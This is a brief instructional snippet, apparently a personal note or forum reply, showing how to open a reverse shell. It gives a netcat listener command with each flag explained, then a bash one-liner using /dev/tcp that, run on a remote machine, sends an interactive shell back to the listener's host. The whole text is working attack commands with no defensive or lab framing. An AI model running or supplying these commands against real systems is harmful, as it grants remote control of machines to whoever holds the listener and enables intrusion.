On your host: `nc -nvlp [port]` n makes for numeric IPs only (no dns), v makes it verbose, l is for listen mode, p specifies local port.

On the machine you're sshed into: `bash -i >&/dev/tcp/[your host IP]/[port] 0>&1`

